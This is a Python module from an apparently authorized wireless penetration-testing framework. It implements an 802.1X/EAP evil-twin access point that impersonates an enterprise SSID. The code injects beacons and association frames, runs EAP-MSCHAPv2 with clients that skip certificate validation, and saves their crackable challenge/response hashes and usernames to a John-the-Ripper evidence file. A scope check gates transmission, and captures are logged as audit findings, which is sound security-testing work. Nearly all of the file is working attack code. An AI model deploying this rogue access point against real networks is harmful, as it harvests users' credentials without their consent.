# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""The enterprise evil twin — an 802.1X/EAP twin that tests certificate trust.

Enterprise Wi-Fi authenticates over EAP (commonly PEAP-MSCHAPv2) against a
server, not a pre-shared key. This module impersonates such a network: it stands
the target SSID as a WPA2-Enterprise access point and runs the 802.1X exchange,
so a client that does not validate the server completes MSCHAPv2 against it and
leaks a crackable challenge/response plus its identity — while a client that
validates refuses and leaks nothing. So a capture *is* the finding that the
client's certificate validation is off.

The image carries no 802.1X authenticator (hostapd), and `wpa_supplicant`'s AP
mode cannot be one, so the AP is stood **in software on a monitor interface**:
`apframes.py` builds the beacon, the probe/auth/association responses and the
EAPOL data frames; `eap.EapServer` drives the MSCHAPv2 exchange; and this module
is the loop between them — beacon, take a client through association, run EAP
over EAPOL, and capture. It **transmits**, so `start` is scope-gated at the core
like the rogue AP: the SSID must be authorized before any radio work. A capture
is split by trust (the crackable material to an on-disk evidence file; the
identity, a hash and the finding to the engagement log and the API).
"""
import os
import socket
import threading
import time

from . import apframes, capture, dot11, eap, radio, sniff
from .module import Module, ModuleError, audit_wifi, register

_RADIOTAP = b"\x00\x00\x08\x00\x00\x00\x00\x00"        # inject with defaults
_MON = "pomet0"                                        # the twin's monitor vif
EVILTWIN_BSSID = "02:00:00:e7:11:1c"                   # a locally-administered AP


@register
class EvilTwin(Module):
    NAME = "eviltwin"
    SIDE = "red"
    INTERFACES = ("audit",)
    TRANSMITS = True

    def __init__(self, core):
        super().__init__(core)
        self._ssid = None
        self._channel = 1
        self._eap = "mschapv2"          # the live method; peap/ttls need the TLS tunnel
        self._bssid = EVILTWIN_BSSID
        self._iface = None
        self._mon = None
        self._running = False
        self._error = None
        self._captures = []
        self._stations = {}             # client MAC -> eap.EapServer
        self._seq = 0
        self._stop = threading.Event()
        self._thread = None
        self._lock = threading.Lock()

    # --- lifecycle -----------------------------------------------------

    def configure(self, ssid=None, channel=None, eap=None):
        if self._running:
            raise ModuleError("eviltwin: configure it before starting it")
        if ssid is not None:
            self._ssid = str(ssid)
        if channel is not None:
            self._channel = int(channel)
        if eap is not None:
            e = str(eap).lower()
            if e not in ("peap-mschapv2", "ttls-mschapv2", "mschapv2"):
                raise ModuleError("eviltwin: eap must be peap-mschapv2, "
                                  "ttls-mschapv2 or mschapv2")
            # The live AP runs bare EAP-MSCHAPv2 today; peap/ttls are accepted
            # as the method to offer once the TLS tunnel lands (a refinement),
            # but the inner exchange is MSCHAPv2 either way. status() reports
            # what actually runs.
            self._eap = e

    def start(self):
        if self._running:
            return
        if not self._ssid:
            raise ModuleError("eviltwin: set an ssid first (configure ssid=...)")
        # the scope gate, at the core and before any radio work: the SSID this
        # twin impersonates must be authorized (it transmits).
        ok, why = self.core.authorize_transmit("ssid", self._ssid,
                                                module=self.NAME)
        if not ok:
            self._error = why
            raise ModuleError(f"eviltwin: refused — {why}")
        if not radio.available():
            raise ModuleError("eviltwin: iw/ip not found (cannot drive the radio)")
        iface = audit_wifi(self.core.state_dir)
        if not iface:
            raise ModuleError("eviltwin: no audit radio — give a Wi-Fi "
                              "interface the audit role first")
        try:
            self._mon = radio.monitor_up(iface, mon=_MON)
            radio.set_channel(self._mon, self._channel)
        except OSError as e:
            raise ModuleError(f"eviltwin: {e}")
        with self._lock:
            self._stations = {}
        self._iface, self._error, self._seq = iface, None, 0
        self._running = True
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()
        self.core.log_event(event="eviltwin.start", ssid=self._ssid,
                            bssid=self._bssid, channel=self._channel)

    def stop(self):
        if not self._running:
            return
        self._stop.set()
        t = self._thread
        if t is not None:
            t.join(timeout=2)
        self._thread = None
        if self._mon is not None:
            radio.monitor_down(self._mon)
            self._mon = None
        if self._iface:
            radio.link_up(self._iface)
        self._running = False
        self.core.log_event(event="eviltwin.stop", ssid=self._ssid)

    def running(self):
        return self._thread is not None and self._thread.is_alive()

    # --- the software AP loop (monitor inject + capture) ----------------

    def _inject(self, sock, frame):
        self._seq = (self._seq + 1) & 0xfff
        try:
            sock.send(_RADIOTAP + frame)
        except OSError:
            pass

    def _run(self):
        try:
            sock = sniff.open_monitor(self._mon)
        except OSError as e:
            self._error = str(e)
            self._running = False
            return
        last_beacon = 0.0
        while not self._stop.is_set():
            now = time.monotonic()
            if now - last_beacon >= 0.1:
                self._inject(sock, apframes.beacon(self._bssid, self._ssid,
                                                   self._channel, self._seq))
                last_beacon = now
            try:
                pkt = sock.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            f = dot11.parse(pkt)
            if f.ok:
                self._handle(sock, f)
        try:
            sock.close()
        except OSError:
            pass

    def _handle(self, sock, f):
        sta = f.transmitter or f.addr2
        if not sta or sta == self._bssid:
            return
        # a client's EAPOL (802.1X) data frame to us: drive the EAP exchange
        payload = capture.eapol_payload(f)
        if payload is not None:
            if len(payload) >= 2 and payload[1] == 1:       # EAPOL-Start
                self._begin(sock, sta)
                return
            srv = self._stations.get(sta)
            eapp = apframes.eap_of_eapol(payload) if srv else None
            if srv and eapp:
                reply, cap = srv.feed(eapp)
                if cap is not None:
                    self._record(cap)
                if reply is not None:
                    self._inject(sock, apframes.data_eapol(
                        self._bssid, sta, apframes.eapol(reply), self._seq))
            return
        # management: probe (for our SSID or wildcard) -> respond; auth -> auth;
        # association -> associate and open the EAP exchange
        if f.name == "probe-req" and f.ssid in (None, "", self._ssid):
            self._inject(sock, apframes.probe_resp(self._bssid, sta, self._ssid,
                                                   self._channel, self._seq))
        elif f.name == "auth" and f.addr1 == self._bssid:
            self._inject(sock, apframes.auth_resp(self._bssid, sta, self._seq))
        elif f.name in ("assoc-req", "reassoc-req") and f.addr1 == self._bssid:
            self._inject(sock, apframes.assoc_resp(self._bssid, sta, 1, self._seq))
            self._begin(sock, sta)

    def _begin(self, sock, sta):
        """open a fresh EAP server session for @sta and send Request/Identity"""
        srv = eap.EapServer(os.urandom(16), self._ssid)
        with self._lock:
            self._stations[sta] = srv
        first = srv.start()
        self._inject(sock, apframes.data_eapol(self._bssid, sta,
                                               apframes.eapol(first), self._seq))

    # --- the capture pipeline ------------------------------------------

    def begin_capture(self, auth_challenge, essid=None):
        """open an EAP server session with a fixed AuthenticatorChallenge (tests)"""
        srv = eap.EapServer(auth_challenge, essid or self._ssid)
        self._stations["_test"] = srv
        return srv

    def server_hello(self, sta="_test"):
        """the first frame the server sends (EAP-Request/Identity), or None"""
        srv = self._stations.get(sta)
        return srv.start() if srv else None

    def drive(self, eap_bytes, sta="_test"):
        """one step of @sta's server exchange on a received EAP frame:
        ``(next_frame_or_None, public_capture_or_None)``."""
        srv = self._stations.get(sta)
        if srv is None:
            return None, None
        reply, cap = srv.feed(eap_bytes)
        return reply, (self._record(cap) if cap else None)

    def ingest(self, eap_bytes, sta="_test"):
        return self.drive(eap_bytes, sta)[1]

    def _record(self, rec):
        """the crackable line to the on-disk evidence file; the identity, a hash
        and the finding (certificate not validated) to the log and the API."""
        ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        capdir = os.path.join(self.core.state_dir, "captures")
        try:
            os.makedirs(capdir, exist_ok=True)
            with open(os.path.join(capdir, "eviltwin.jtr"), "a") as fh:
                fh.write(rec["jtr"] + "\n")
        except OSError:
            pass
        pub = {"ts": ts, "username": rec["username"], "essid": rec["essid"],
               "hash": rec["hash"], "validated_cert": rec["validated_cert"]}
        with self._lock:
            self._captures.append(pub)
        self.core.log_event(event="eviltwin.capture", username=rec["username"],
                            essid=rec["essid"], hash=rec["hash"],
                            validated_cert=rec["validated_cert"])
        return pub

    # --- reporting -----------------------------------------------------

    def captures(self):
        with self._lock:
            return list(self._captures)

    def status(self):
        capfile = os.path.join(self.core.state_dir, "captures", "eviltwin.jtr")
        with self._lock:
            n_cap, n_sta = len(self._captures), len(
                [k for k in self._stations if k != "_test"])
        return {"ssid": self._ssid, "bssid": self._bssid,
                "channel": self._channel, "eap": self._eap,
                "method": "eap-mschapv2", "iface": self._iface,
                "running": self.running(), "clients": n_sta, "captures": n_cap,
                "file": capfile if n_cap else None, "error": self._error}


